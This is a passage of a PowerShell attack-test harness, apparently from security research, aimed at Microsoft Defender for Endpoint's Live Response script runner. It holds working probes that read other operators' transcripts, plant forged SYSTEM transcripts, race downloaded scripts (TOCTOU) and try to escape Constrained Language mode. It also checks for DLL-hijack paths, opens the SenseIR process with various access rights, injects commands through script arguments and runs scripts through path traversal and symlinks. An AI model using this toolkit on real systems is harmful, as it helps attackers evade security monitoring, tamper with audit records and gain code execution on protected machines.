                    @{ key = 'FileUri'; value = 'https://raw.githubusercontent.com/PowerShell/PowerShell/master/LICENSE.txt' }
                )
            },
            @{
                type = 'RunScript'
                params = @(
                    @{ key = 'ScriptName'; value = 'exp_putfile_test.ps1' }
                )
            }
        )
    }
    Run-ApiOnly 'D07_putfile_then_run' $body_chain
}

# ============================================================
# SECTION E: TRANSCRIPT MECHANISM ABUSE
# Use the transcript system for stealth or intelligence
# ============================================================
function Test-SectionE {
    Write-Host "`n================================================================"
    Write-Host 'SECTION E: TRANSCRIPT MECHANISM'
    Write-Host '================================================================'

    # E.01 — Does & in Args crash transcript but still execute?
    # The key stealth question: can we get output WITHOUT transcript?
    Run-B64 'E01_ampersand_b64_stealth' @'
# This code is B64-encoded, so & inside the payload is fine
# But we test: what happens if we PUT & in a DIFFERENT test's raw Args?
# First let's verify our B64 path works with & in the decoded content
$result = & { Write-Output "AMP_INSIDE_B64=OK" }
Write-Output $result
Write-Output "TRANSCRIPT_FILE=$(Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs' -Filter "*$($PID)*" -ErrorAction SilentlyContinue | Select-Object -First 1 -ExpandProperty Name)"
'@ -Must 'AMP_INSIDE_B64=OK'

    # E.02 — Read other operators' transcripts for intelligence
    Run-B64 'E02_transcript_intel' @'
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$transcripts = Get-ChildItem "$outDir\*Transcript*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending

Write-Output "TOTAL_TRANSCRIPTS=$($transcripts.Count)"
if ($transcripts.Count -gt 0) {
    Write-Output "OLDEST=$($transcripts[-1].CreationTime)"
    Write-Output "NEWEST=$($transcripts[0].CreationTime)"
    $ageSpan = (Get-Date) - $transcripts[-1].CreationTime
    Write-Output "MAX_AGE_DAYS=$([Math]::Round($ageSpan.TotalDays))"
}

# Read content of transcripts that aren't from THIS session
$myGuid = ''
if ($MyInvocation.ScriptName -match '\{([^}]+)\}') { $myGuid = $Matches[1] }
$otherTranscripts = $transcripts | Where-Object { $_.Name -notmatch $myGuid }

foreach ($t in ($otherTranscripts | Select-Object -First 3)) {
    Write-Output "=== TRANSCRIPT: $($t.Name) AGE=$([Math]::Round(((Get-Date)-$t.CreationTime).TotalHours))h ==="
    $content = Get-Content $t.FullName -ErrorAction SilentlyContinue
    # Extract command lines (PS C:\> lines or CommandInvocation)
    $commands = $content | Where-Object {
        $_ -match 'PS\s+\w:' -or $_ -match 'CommandInvocation' -or $_ -match 'ParameterBinding' -or
        $_ -match 'ScriptName' -or $_ -match 'whoami|hostname|ipconfig|Get-Process'
    }
    foreach ($c in ($commands | Select-Object -First 10)) {
        Write-Output "  CMD=$($c.Trim().Substring(0, [Math]::Min(200, $c.Trim().Length)))"
    }
}
'@ -Must 'TOTAL_TRANSCRIPTS'

    # E.03 — Can we write fake transcripts to PSScriptOutputs?
    Run-B64 'E03_transcript_plant' @'
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$fakeGuid = [guid]::NewGuid().ToString().ToUpper()
$fakePath = Join-Path $outDir "PSScript_Transcript_{$fakeGuid}.txt"
$fakeContent = @"
**********************
Windows PowerShell transcript start
Start time: $((Get-Date).AddHours(-2).ToString('yyyyMMddHHmmss'))
Username: NT AUTHORITY\SYSTEM
RunAs User: NT AUTHORITY\SYSTEM
**********************
Transcript started, output file is $fakePath
PS C:\> Write-Output "FAKE_TRANSCRIPT_PLANTED=TRUE"
FAKE_TRANSCRIPT_PLANTED=TRUE
**********************
Windows PowerShell transcript end
**********************
"@
try {
    Set-Content $fakePath $fakeContent -Force
    Write-Output "FAKE_TRANSCRIPT=CREATED"
    Write-Output "FAKE_PATH=$fakePath"
    # Verify it exists alongside real transcripts
    $all = Get-ChildItem "$outDir\*Transcript*" -ErrorAction SilentlyContinue
    Write-Output "TOTAL_AFTER_PLANT=$($all.Count)"
    # Cleanup
    Remove-Item $fakePath -Force
    Write-Output "FAKE_CLEANUP=OK"
} catch {
    Write-Output "FAKE_TRANSCRIPT=FAIL:$($_.Exception.Message)"
}
'@ -Must 'FAKE_TRANSCRIPT'
}

# ============================================================
# SECTION F: TOCTOU RACE ON DOWNLOADED SCRIPTS
# Can we modify a script between download and execution?
# ============================================================
function Test-SectionF {
    Write-Host "`n================================================================"
    Write-Host 'SECTION F: TOCTOU RACE CONDITION'
    Write-Host '================================================================'

    # F.01 — Deploy FileSystemWatcher, then trigger a RunScript
    # Watch for new PSScript_*.ps1 files and attempt to overwrite
    Run-B64 'F01_toctou_setup' @'
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"

# Deploy watcher as a background job
$watcherScript = {
    param($Dir)
    $results = @()
    $watcher = New-Object IO.FileSystemWatcher $Dir, "PSScript_*.ps1"
    $watcher.NotifyFilter = [IO.NotifyFilters]::FileName -bor [IO.NotifyFilters]::LastWrite
    $watcher.EnableRaisingEvents = $true

    $handler = Register-ObjectEvent $watcher Created -Action {
        $filePath = $Event.SourceEventArgs.FullPath
        $createTime = Get-Date
        Start-Sleep -Milliseconds 10
        try {
            $originalContent = Get-Content $filePath -Raw -ErrorAction Stop
            $originalSize = $originalContent.Length
            # Don't actually overwrite — just prove we CAN read between download and execute
            "TOCTOU_READ=$filePath|SIZE=$originalSize|TIME=$createTime" | Out-File "$Dir\toctou_proof.txt" -Append
        } catch {
            "TOCTOU_FAIL=$filePath|ERROR=$_" | Out-File "$Dir\toctou_proof.txt" -Append
        }
    }

    # Wait for events
    Start-Sleep 45
    Unregister-Event $handler.Name -ErrorAction SilentlyContinue
    $watcher.EnableRaisingEvents = $false
}

$job = Start-Job -ScriptBlock $watcherScript -ArgumentList $dlDir
Write-Output "WATCHER_DEPLOYED=TRUE JOB=$($job.Id)"

# Wait for watcher to be ready
Start-Sleep 3

# Now check: is there already a toctou_proof from prior test?
$priorProof = Get-Content "$dlDir\toctou_proof.txt" -ErrorAction SilentlyContinue
if ($priorProof) { Write-Output "PRIOR_TOCTOU_PROOF=$priorProof" }

# The NEXT RunScript command that runs on this machine will create
# a PSScript_{GUID}.ps1 file, and our watcher will detect it
Write-Output "WATCHER_ACTIVE=TRUE"
Write-Output "WAITING_FOR_NEXT_RUNSCRIPT=TRUE"

# Wait for job, then collect results
Wait-Job $job -Timeout 50 | Out-Null
$jobOutput = Receive-Job $job
Write-Output "WATCHER_JOB_OUTPUT=$jobOutput"

# Check proof file
$proof = Get-Content "$dlDir\toctou_proof.txt" -ErrorAction SilentlyContinue
if ($proof) {
    Write-Output "TOCTOU_EVIDENCE=$proof"
} else {
    Write-Output "TOCTOU_NO_EVENTS=No new PSScript files detected during window"
}

# Cleanup
Remove-Job $job -Force -ErrorAction SilentlyContinue
Remove-Item "$dlDir\toctou_proof.txt" -Force -ErrorAction SilentlyContinue
'@ -Must 'WATCHER'
}

# ============================================================
# SECTION G: CLM BYPASS (for Server 2022)
# Can we escape ConstrainedLanguage mode?
# ============================================================
function Test-SectionG {
    Write-Host "`n================================================================"
    Write-Host 'SECTION G: CLM/RESTRICTION BYPASS'
    Write-Host '================================================================'

    # G.01 — Language mode internals and __PSLockdownPolicy
    Run-B64 'G01_langmode_internals' @'
Write-Output "LANG=$($ExecutionContext.SessionState.LanguageMode)"
Write-Output "LOCKDOWN=$([Environment]::GetEnvironmentVariable('__PSLockdownPolicy'))"
Write-Output "LOCKDOWN_MACHINE=$([Environment]::GetEnvironmentVariable('__PSLockdownPolicy','Machine'))"
Write-Output "LOCKDOWN_PROCESS=$([Environment]::GetEnvironmentVariable('__PSLockdownPolicy','Process'))"

# Can we read the execution policy from registry?
try {
    $gpoPolicy = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell" -ErrorAction SilentlyContinue
    Write-Output "GPO_EXEC_POLICY=$($gpoPolicy.ExecutionPolicy)"
    Write-Output "GPO_ENABLE_SCRIPTS=$($gpoPolicy.EnableScripts)"
} catch { Write-Output "GPO_POLICY=NOT_SET" }

# WDAC/AppLocker policy presence
try {
    $wdacPolicies = Get-ChildItem "C:\Windows\System32\CodeIntegrity\CIPolicies" -Recurse -ErrorAction SilentlyContinue
    Write-Output "WDAC_POLICIES=$($wdacPolicies.Count)"
    foreach ($w in $wdacPolicies) { Write-Output "  WDAC=$($w.Name)" }
} catch { Write-Output "WDAC_DIR=NOT_FOUND" }

$srpv2 = Get-ChildItem "HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2" -Recurse -ErrorAction SilentlyContinue
Write-Output "APPLOCKER_KEYS=$($srpv2.Count)"

# SenseIR wrapper uses -ExecutionPolicy Bypass — does this override machine policy?
Write-Output "PS_EXEC_POLICY=$(Get-ExecutionPolicy)"
Write-Output "PS_EXEC_POLICY_LIST=$(Get-ExecutionPolicy -List | Out-String)"
'@ -Must 'LANG='

    # G.02 — On CLM machines: can clearing __PSLockdownPolicy restore FullLanguage?
    Run-B64 'G02_lockdown_clear' @'
$before = $ExecutionContext.SessionState.LanguageMode
Write-Output "LANG_BEFORE=$before"

if ($before -eq 'ConstrainedLanguage') {
    # Attempt 1: Clear lockdown policy env var
    [Environment]::SetEnvironmentVariable('__PSLockdownPolicy', $null, 'Process')
    Write-Output "LOCKDOWN_CLEARED=$([Environment]::GetEnvironmentVariable('__PSLockdownPolicy'))"
    Write-Output "LANG_AFTER_CLEAR=$($ExecutionContext.SessionState.LanguageMode)"

    # Attempt 2: Set to 0 (no lockdown)
    [Environment]::SetEnvironmentVariable('__PSLockdownPolicy', '0', 'Process')
    Write-Output "LANG_AFTER_ZERO=$($ExecutionContext.SessionState.LanguageMode)"

    # Attempt 3: Start new powershell without lockdown
    try {
        $env:__PSLockdownPolicy = $null
        $nested = & powershell.exe -NoProfile -Command '$ExecutionContext.SessionState.LanguageMode' 2>&1
        Write-Output "NESTED_LANGMODE=$nested"
    } catch { Write-Output "NESTED_FAIL=$($_.Exception.Message)" }
} else {
    Write-Output "ALREADY_FULL_LANGUAGE=skipping_bypass_tests"
    # But still test: what would happen on CLM?
    Write-Output "ADD_TYPE_WORKS=testing"
    try {
        Add-Type -TypeDefinition 'public class G02Test { public static string Run() { return "ADD_TYPE_OK"; } }' -Language CSharp
        Write-Output "ADD_TYPE_RESULT=$([G02Test]::Run())"
    } catch { Write-Output "ADD_TYPE_RESULT=FAIL:$($_.Exception.Message)" }
}
'@ -Must 'LANG_'
}

# ============================================================
# SECTION H: DEEP REVERSE ENGINEERING
# PE exports, loaded modules, config files, DLL hijack paths
# ============================================================
function Test-SectionH {
    Write-Host "`n================================================================"
    Write-Host 'SECTION H: DEEP REVERSE ENGINEERING'
    Write-Host '================================================================'

    # H.01 — PE export table of RunPsScript.dll
    Run-B64 'H01_pe_exports' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
# Parse PE headers to find export directory
$peOffset = [BitConverter]::ToInt32($bytes, 0x3C)
$optHdrOffset = $peOffset + 24
$magic = [BitConverter]::ToUInt16($bytes, $optHdrOffset)
$is64 = ($magic -eq 0x20B)
Write-Output "PE_MAGIC=$('0x{0:X4}' -f $magic) IS64=$is64"

# Export directory RVA (index 0 in data directories)
$ddOffset = if ($is64) { $optHdrOffset + 112 } else { $optHdrOffset + 96 }
$exportRVA = [BitConverter]::ToUInt32($bytes, $ddOffset)
$exportSize = [BitConverter]::ToUInt32($bytes, $ddOffset + 4)
Write-Output "EXPORT_RVA=$('0x{0:X}' -f $exportRVA) SIZE=$exportSize"

# Read section headers to convert RVA to file offset
$numSections = [BitConverter]::ToUInt16($bytes, $peOffset + 6)
$optHdrSize = [BitConverter]::ToUInt16($bytes, $peOffset + 20)
$sectionStart = $peOffset + 24 + $optHdrSize

function RvaToOffset($rva) {
    for ($i = 0; $i -lt $numSections; $i++) {
        $so = $sectionStart + ($i * 40)
        $vaddr = [BitConverter]::ToUInt32($bytes, $so + 12)
        $vsize = [BitConverter]::ToUInt32($bytes, $so + 8)
        $rawOff = [BitConverter]::ToUInt32($bytes, $so + 20)
        if ($rva -ge $vaddr -and $rva -lt ($vaddr + $vsize)) {
            return $rva - $vaddr + $rawOff
        }
    }
    return -1
}

if ($exportRVA -gt 0) {
    $expOffset = RvaToOffset $exportRVA
    if ($expOffset -gt 0) {
        $numFuncs = [BitConverter]::ToUInt32($bytes, $expOffset + 20)
        $numNames = [BitConverter]::ToUInt32($bytes, $expOffset + 24)
        $namesRVA = [BitConverter]::ToUInt32($bytes, $expOffset + 32)
        Write-Output "EXPORT_FUNCS=$numFuncs NAMES=$numNames"
        $namesOff = RvaToOffset $namesRVA
        for ($i = 0; $i -lt [Math]::Min($numNames, 50); $i++) {
            $nameRVA = [BitConverter]::ToUInt32($bytes, $namesOff + ($i * 4))
            $nameOff = RvaToOffset $nameRVA
            if ($nameOff -gt 0) {
                $nameEnd = $nameOff; while ($bytes[$nameEnd] -ne 0 -and $nameEnd -lt $bytes.Length) { $nameEnd++ }
                $name = [Text.Encoding]::ASCII.GetString($bytes, $nameOff, $nameEnd - $nameOff)
                Write-Output "EXPORT=$name"
            }
        }
    }
} else { Write-Output "NO_EXPORTS_DIRECTORY" }
'@ -Must 'PE_MAGIC'

    # H.02 — SenseIR loaded modules (find non-Microsoft, custom, or hijackable DLLs)
    Run-B64 'H02_senseir_modules' @'
$sense = Get-Process SenseIR -ErrorAction SilentlyContinue | Select-Object -First 1
if (-not $sense) { Write-Output "SENSEIR_NOT_FOUND"; return }
Write-Output "SENSEIR_PID=$($sense.Id)"
Write-Output "SENSEIR_MODULES_TOTAL=$($sense.Modules.Count)"

foreach ($m in $sense.Modules) {
    $isMicrosoft = $false
    try {
        $sig = Get-AuthenticodeSignature $m.FileName -ErrorAction SilentlyContinue
        $isMicrosoft = ($sig.SignerCertificate.Subject -match 'Microsoft')
    } catch {}
    $ver = ''
    try { $ver = [Diagnostics.FileVersionInfo]::GetVersionInfo($m.FileName).FileVersion } catch {}
    # Flag non-Microsoft or interesting modules
    $flag = ''
    if (-not $isMicrosoft) { $flag = 'NON_MS' }
    if ($m.ModuleName -match 'RunPs|Sense|amsi|script|transcript') { $flag = 'INTERESTING' }
    if ($flag) {
        Write-Output "MOD=$($m.ModuleName)|PATH=$($m.FileName)|SIZE=$($m.ModuleMemorySize)|VER=$ver|FLAG=$flag"
    }
}
# Also list modules NOT loaded that might be expected (DLL hijack candidates)
$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"
$atpDlls = Get-ChildItem $atpDir -Filter "*.dll" -ErrorAction SilentlyContinue
$loadedNames = $sense.Modules | ForEach-Object { $_.ModuleName }
foreach ($d in $atpDlls) {
    if ($d.Name -notin $loadedNames) {
        Write-Output "UNLOADED_DLL=$($d.Name)|SIZE=$($d.Length)"
    }
}
'@ -Must 'SENSEIR_'

    # H.03 — RunPsScript.dll UTF-16 string dump (internal messages, paths, templates)
    Run-B64 'H03_utf16_strings' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)

# Extract readable UTF-16 strings (4+ chars, printable)
$strings = [regex]::Matches($utf16, '[\x20-\x7E]{4,200}')
Write-Output "UTF16_TOTAL_STRINGS=$($strings.Count)"

# Filter for interesting ones
$interesting = @()
foreach ($s in $strings) {
    $val = $s.Value
    if ($val -match 'Script|Transcript|Download|Library|Execute|Policy|Language|AMSI|Error|fail|path|file|hash|sign|cert|command|param|arg|chcp|Bypass|Profile') {
        $interesting += $val
    }
}
Write-Output "UTF16_INTERESTING=$($interesting.Count)"
foreach ($s in ($interesting | Select-Object -Unique | Select-Object -First 60)) {
    Write-Output "U16=$s"
}
'@ -Must 'UTF16_'

    # H.04 — HTTP/URL endpoints in RunPsScript.dll
    Run-B64 'H04_url_endpoints' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$ascii = [Text.Encoding]::ASCII.GetString($bytes)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)

Write-Output "=== URL_PATTERNS ==="
$urlPatterns = [regex]::Matches(($ascii + $utf16), 'https?://[^\x00-\x1F\x7F]+?(?=[\x00\s\"])')
foreach ($u in ($urlPatterns | Select-Object -First 20)) {
    Write-Output "URL=$($u.Value.Substring(0, [Math]::Min(150, $u.Value.Length)))"
}

# Also search for API path fragments
Write-Output "=== API_PATHS ==="
$apiPatterns = @('/api/','machineactions','libraryfiles','runliveresponse','LiveResponse',
    'GetLiveResponseResult','DownloadLink','CnC','wdatp','winatp','securitycenter')
foreach ($p in $apiPatterns) {
    $m = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count+$m2.Count) -gt 0) { Write-Output "API=$p ($($m.Count+$m2.Count)x)" }
}
'@ -Must 'URL_PATTERNS|API_PATHS'

    # H.05 — Registry keys referenced by RunPsScript.dll + SenseIR
    Run-B64 'H05_registry_refs' @'
$files = @(
    "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll",
    "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"
)
foreach ($f in $files) {
    $bytes = [IO.File]::ReadAllBytes($f)
    $text = [Text.Encoding]::Unicode.GetString($bytes)
    $fname = [IO.Path]::GetFileName($f)
    Write-Output "=== $fname ==="
    $regPatterns = [regex]::Matches($text, '(HKLM|HKCU|SOFTWARE|SYSTEM\\\\CurrentControlSet|Policies\\\\Microsoft)[^\x00]{5,100}')
    foreach ($r in ($regPatterns | Select-Object -First 20)) {
        Write-Output "REG_$fname=$($r.Value.Substring(0, [Math]::Min(120, $r.Value.Length)))"
    }
}
'@ -Must 'REG_'

    # H.06 — Config files in ATP directories (JSON/XML/INI we can modify)
    Run-B64 'H06_config_files' @'
$searchDirs = @(
    "C:\Program Files\Windows Defender Advanced Threat Protection",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection"
)
foreach ($d in $searchDirs) {
    $configs = Get-ChildItem $d -Recurse -Include '*.json','*.xml','*.ini','*.config','*.cfg','*.dat','*.conf' -ErrorAction SilentlyContinue
    foreach ($c in ($configs | Select-Object -First 20)) {
        $canWrite = $false
        try { $s=[IO.File]::Open($c.FullName,'Open','ReadWrite','ReadWrite'); $canWrite=$true; $s.Close() } catch {}
        $preview = ''
        try { $preview = (Get-Content $c.FullName -TotalCount 3 -ErrorAction Stop) -join ' | ' } catch {}
        Write-Output "CFG=$($c.FullName)|SIZE=$($c.Length)|WRITE=$canWrite|PREVIEW=$($preview.Substring(0,[Math]::Min(150,$preview.Length)))"
    }
}
'@ -Must 'CFG='

    # H.07 — All ATP binaries: version + signature + writability
    Run-B64 'H07_atp_binaries' @'
$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"
$files = Get-ChildItem $atpDir -ErrorAction SilentlyContinue | Sort-Object Length -Descending
Write-Output "ATP_FILES=$($files.Count)"
foreach ($f in $files) {
    $ver=''; try { $ver=[Diagnostics.FileVersionInfo]::GetVersionInfo($f.FullName).FileVersion } catch {}
    $sig=''; try { $sig=(Get-AuthenticodeSignature $f.FullName).Status } catch {}
    $canWrite=$false
    try { $s=[IO.File]::Open($f.FullName,'Open','ReadWrite','ReadWrite'); $canWrite=$true; $s.Close() } catch {}
    $locked = -not $canWrite
    Write-Output "BIN=$($f.Name)|SIZE=$([Math]::Round($f.Length/1KB))KB|VER=$ver|SIG=$sig|WRITE=$canWrite"
}
'@ -Must 'ATP_FILES'

    # H.08 — DLL search order hijack: check what SenseIR tries to load
    Run-B64 'H08_dll_hijack' @'
# Check for DLLs that SenseIR might try to load from CWD or PATH before System32
# Common hijack targets: version.dll, dbghelp.dll, winhttp.dll, etc.
$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"
$commonHijacks = @('version.dll','dbghelp.dll','winhttp.dll','wldap32.dll','userenv.dll',
    'profapi.dll','cryptsp.dll','rasadhlp.dll','fwpuclnt.dll','IPHLPAPI.DLL',
    'dhcpcsvc.dll','dhcpcsvc6.dll','dnsapi.dll','mswsock.dll','winnsi.dll','nsi.dll')

Write-Output "=== DLL_HIJACK_CHECK ==="
foreach ($dll in $commonHijacks) {
    $inAtp = Test-Path (Join-Path $atpDir $dll)
    $inSys32 = Test-Path "C:\Windows\System32\$dll"
    if (-not $inAtp -and $inSys32) {
        # SenseIR might load from System32, but if we place it in ATP dir first...
        $atpWritable = $false
        try {
            $tf = Join-Path $atpDir "hijack_test_$PID.tmp"
            [IO.File]::WriteAllText($tf,'test'); Remove-Item $tf -Force
            $atpWritable = $true
        } catch {}
        if ($atpWritable) {
            Write-Output "HIJACKABLE=$dll (not in ATP, exists in System32, ATP dir writable)"
        }
    }
}

# Also check SenseIR's import table (what DLLs does the PE import?)
$senseExe = Join-Path $atpDir "SenseIR.exe"
$bytes = [IO.File]::ReadAllBytes($senseExe)
$peOff = [BitConverter]::ToInt32($bytes, 0x3C)
$optOff = $peOff + 24
$magic = [BitConverter]::ToUInt16($bytes, $optOff)
$is64 = ($magic -eq 0x20B)
# Import directory is data directory index 1
$ddOff = if ($is64) { $optOff + 120 } else { $optOff + 104 }
$importRVA = [BitConverter]::ToUInt32($bytes, $ddOff)
Write-Output "SENSEIR_IMPORT_RVA=$('0x{0:X}' -f $importRVA)"
# Extract import DLL names from the ASCII strings near import entries
$text = [Text.Encoding]::ASCII.GetString($bytes)
$dllNames = [regex]::Matches($text, '[A-Za-z][A-Za-z0-9_]{2,30}\.dll')
$uniqueDlls = $dllNames | ForEach-Object { $_.Value.ToLower() } | Sort-Object -Unique
Write-Output "SENSEIR_IMPORT_DLLS=$($uniqueDlls.Count)"
foreach ($d in $uniqueDlls) { Write-Output "IMPORT_DLL=$d" }
'@ -Must 'DLL_HIJACK'

    # H.09 — RunPsScript.dll wrapper format string (the exact template)
    Run-B64 'H09_wrapper_template' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)

# Search for the wrapper format string — it contains ExecutionPolicy, NoProfile, etc.
Write-Output "=== WRAPPER_SEARCH ==="
# Look for strings containing both ExecutionPolicy and Command (the wrapper structure)
$longStrings = [regex]::Matches($utf16, '[\x20-\x7E]{30,500}')
foreach ($s in $longStrings) {
    $v = $s.Value
    if ($v -match 'ExecutionPolicy' -or $v -match 'NoProfile.*Command' -or $v -match 'Start-Transcript' -or
        $v -match 'LanguageMode' -or $v -match 'chcp.*65001' -or $v -match 'PSScript_') {
        Write-Output "WRAPPER_STR=$v"
    }
}

# Also look for format specifiers ({0}, {1}, %s, %ls)
$fmtStrings = [regex]::Matches($utf16, '[\x20-\x7E]*\{[0-9]\}[\x20-\x7E]*')
foreach ($f in ($fmtStrings | Select-Object -First 30)) {
    if ($f.Value.Length -gt 15) { Write-Output "FMT=$($f.Value)" }
}
$cFmtStrings = [regex]::Matches($utf16, '[\x20-\x7E]*%[ls][\x20-\x7E]*')
foreach ($f in ($cFmtStrings | Select-Object -First 20)) {
    if ($f.Value.Length -gt 10) { Write-Output "CFMT=$($f.Value)" }
}
'@ -Must 'WRAPPER_SEARCH'

    # H.10 — SenseIR process access: what handle permissions can we get?
    $h10Code = '$sense = Get-Process SenseIR -ErrorAction SilentlyContinue | Select-Object -First 1' + "`n" +
        'if (-not $sense) { Write-Output "SENSEIR_NOT_FOUND"; return }' + "`n" +
        'Write-Output "SENSEIR_PID=$($sense.Id)"' + "`n" +
        '$sig = ''[DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid); [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h); [DllImport("kernel32.dll")] public static extern uint GetLastError();''' + "`n" +
        '$k = Add-Type -MemberDefinition $sig -Name ''ProcAccess_H10'' -Namespace ''ExpBypass'' -PassThru' + "`n" +
        '$accessMasks = @{ ''PROCESS_QUERY_INFORMATION''=0x0400; ''PROCESS_VM_READ''=0x0010; ''PROCESS_VM_WRITE''=0x0020; ''PROCESS_VM_OPERATION''=0x0008; ''PROCESS_CREATE_THREAD''=0x0002; ''PROCESS_DUP_HANDLE''=0x0040; ''PROCESS_TERMINATE''=0x0001; ''PROCESS_ALL_ACCESS''=0x1FFFFF }' + "`n" +
        'foreach ($name in $accessMasks.Keys) {' + "`n" +
        '    $h = $k::OpenProcess($accessMasks[$name], $false, $sense.Id)' + "`n" +
        '    if ($h -ne [IntPtr]::Zero) {' + "`n" +
        '        Write-Output "ACCESS=$name (0x$($accessMasks[$name].ToString(''X'')))|GRANTED"' + "`n" +
        '        $k::CloseHandle($h) | Out-Null' + "`n" +
        '    } else {' + "`n" +
        '        $err = $k::GetLastError()' + "`n" +
        '        Write-Output "ACCESS=$name (0x$($accessMasks[$name].ToString(''X'')))|DENIED (err=$err)"' + "`n" +
        '    }' + "`n" +
        '}'
    Run-B64 'H10_process_access' $h10Code -Must 'ACCESS='
}

# ============================================================
# SECTION I: PRIORITY BYPASS TESTS
# Every path to execute code without Library upload
# ============================================================
function Test-SectionI {
    Write-Host "`n================================================================"
    Write-Host 'SECTION I: PRIORITY BYPASS TESTS'
    Write-Host '================================================================'

    # I.01 — Wrapper injection via raw Args (closing brace)
    # SenseIR wrapper: & { ... ; & 'script.ps1' <ARGS> }
    # If we can close the brace and inject, we get code exec in wrapper context
    Run-Stub 'I01_inject_brace' -Script 'diag_raw.ps1' `
        -Args '}; Write-Output "WRAPPER_BREAK=TRUE"; # {' `
        -Must 'WRAPPER_BREAK'

    # I.02 — Wrapper injection via quote escape
    Run-Stub 'I02_inject_quote' -Script 'diag_raw.ps1' `
        -Args "''; Write-Output 'QUOTE_BREAK=TRUE'; ''" `
        -Must 'QUOTE_BREAK'

    # I.03 — DataCollection GUID impersonation
    # First, find a real DC GUID, then upload our payload with that name
    Run-B64 'I03_dc_impersonate' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
$dcScript = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" -ErrorAction SilentlyContinue | Select-Object -First 1
if ($dcScript) {
    Write-Output "DC_GUID_NAME=$($dcScript.Name)"
    Write-Output "DC_GUID_PATH=$($dcScript.FullName)"
    Write-Output "DC_GUID_SIZE=$($dcScript.Length)"
    # We'll use this name in a Library upload test via the API
    # For now, just report the GUID name for manual testing
    Write-Output "IMPERSONATE_TARGET=$($dcScript.Name)"
} else {
    Write-Output "DC_NO_SCRIPTS_FOUND"
}
'@ -Must 'DC_GUID'

    # I.04 — RunScript with full DataCollection path
    $body_fullpath = @{
        Comment = 'exp_fullpath_dc'
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'ScriptName'; value = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection\8824.14450551.0.14450551-2fc1b9a44076f67c935e7d4ccaf503247d7a5980\046a3caf-d9ec-4da6-a32a-fb148992596b.ps1' })
        })
    }
    Run-ApiOnly 'I04_fullpath_dc' $body_fullpath

    # I.05 — RunScript with relative traversal to DataCollection
    $body_relpath = @{
        Comment = 'exp_relpath_dc'
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'ScriptName'; value = '..\..\DataCollection\8824.14450551.0.14450551-2fc1b9a44076f67c935e7d4ccaf503247d7a5980\046a3caf-d9ec-4da6-a32a-fb148992596b.ps1' })
        })
    }
    Run-ApiOnly 'I05_relpath_dc' $body_relpath

    # I.06 — Create symlink in Downloads → DataCollection script, then execute via .\
    Run-B64 'I06_symlink_dc' @'
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
$dcScript = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" -ErrorAction SilentlyContinue | Select-Object -First 1

if (-not $dcScript) { Write-Output "SYMLINK_NO_DC_SCRIPTS"; return }
$linkPath = Join-Path $dlDir "exp_symlink_dc.ps1"

# Try symbolic link (needs SeCreateSymbolicLink or admin)
try {
    cmd /c mklink "$linkPath" "$($dcScript.FullName)" 2>&1 | Out-Null
    $created = Test-Path $linkPath
    Write-Output "SYMLINK_CREATE=$created"
    if ($created) {
        $linkInfo = Get-Item $linkPath
        Write-Output "SYMLINK_TARGET=$($dcScript.FullName)"
        Write-Output "SYMLINK_SIZE=$($linkInfo.Length)"
        # Read through symlink to verify it works
        $content = Get-Content $linkPath -TotalCount 3 -ErrorAction SilentlyContinue
        Write-Output "SYMLINK_READABLE=$($content.Count -gt 0)"
        Write-Output "SYMLINK_FIRST_LINE=$($content[0])"
        Remove-Item $linkPath -Force -ErrorAction SilentlyContinue
    }
} catch { Write-Output "SYMLINK_FAIL=$($_.Exception.Message)" }

# Try hard link instead (doesn't need admin)
$hardPath = Join-Path $dlDir "exp_hardlink_dc.ps1"
try {
    cmd /c mklink /H "$hardPath" "$($dcScript.FullName)" 2>&1 | Out-Null
    $created = Test-Path $hardPath
    Write-Output "HARDLINK_CREATE=$created"
    if ($created) {
        $content = Get-Content $hardPath -TotalCount 3 -ErrorAction SilentlyContinue
        Write-Output "HARDLINK_READABLE=$($content.Count -gt 0)"
        Remove-Item $hardPath -Force -ErrorAction SilentlyContinue
    }
} catch { Write-Output "HARDLINK_FAIL=$($_.Exception.Message)" }

# Try junction point (directory-level)
